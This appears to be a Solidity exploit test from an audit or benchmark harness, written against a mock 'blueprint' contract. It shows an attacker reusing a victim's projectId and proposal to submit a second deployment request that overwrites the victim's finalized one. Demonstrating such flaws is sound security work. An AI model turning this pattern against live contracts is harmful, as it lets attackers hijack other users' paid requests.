// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_205_L11_r1 is ExhibitHarness {
    function exploit() internal override {
        address victim = address(0x1234);
        address attacker = address(0x5678);
        address worker = address(0xBEEF);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));
        _impact("token_decimals", 18);
        _impact("victim_mistake", 1);

        // Setup payment token and costs
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        // Fund and approve victim and attacker
        mockToken.mint(victim, 1000e18);
        mockToken.mint(attacker, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);

        // Victim creates first deployment request
        vm.prank(victim);
        bytes32 requestID1 = blueprint.createAgentWithToken(
            projectId,
            "base64Proposal",
            address(0),
            "serverURL1",
            address(mockToken)
        );

        // Finalize first request
        vm.prank(worker);
        blueprint.submitDeploymentRequest(projectId, requestID1);
        vm.prank(worker);
        blueprint.submitProofOfDeployment(projectId, requestID1, "proof");

        // Attacker attempts second request with same projectId and base64Proposal but different serverURL
        vm.prank(attacker);
        (bool success, ) = address(blueprint).call(
            abi.encodeWithSignature(
                "createAgentWithToken(bytes32,string,address,string,address)",
                projectId,
                "base64Proposal",
                address(0),
                "serverURL2",
                address(mockToken)
            )
        );
        assertTrue(success, "second request should succeed to overwrite first");
    }
}
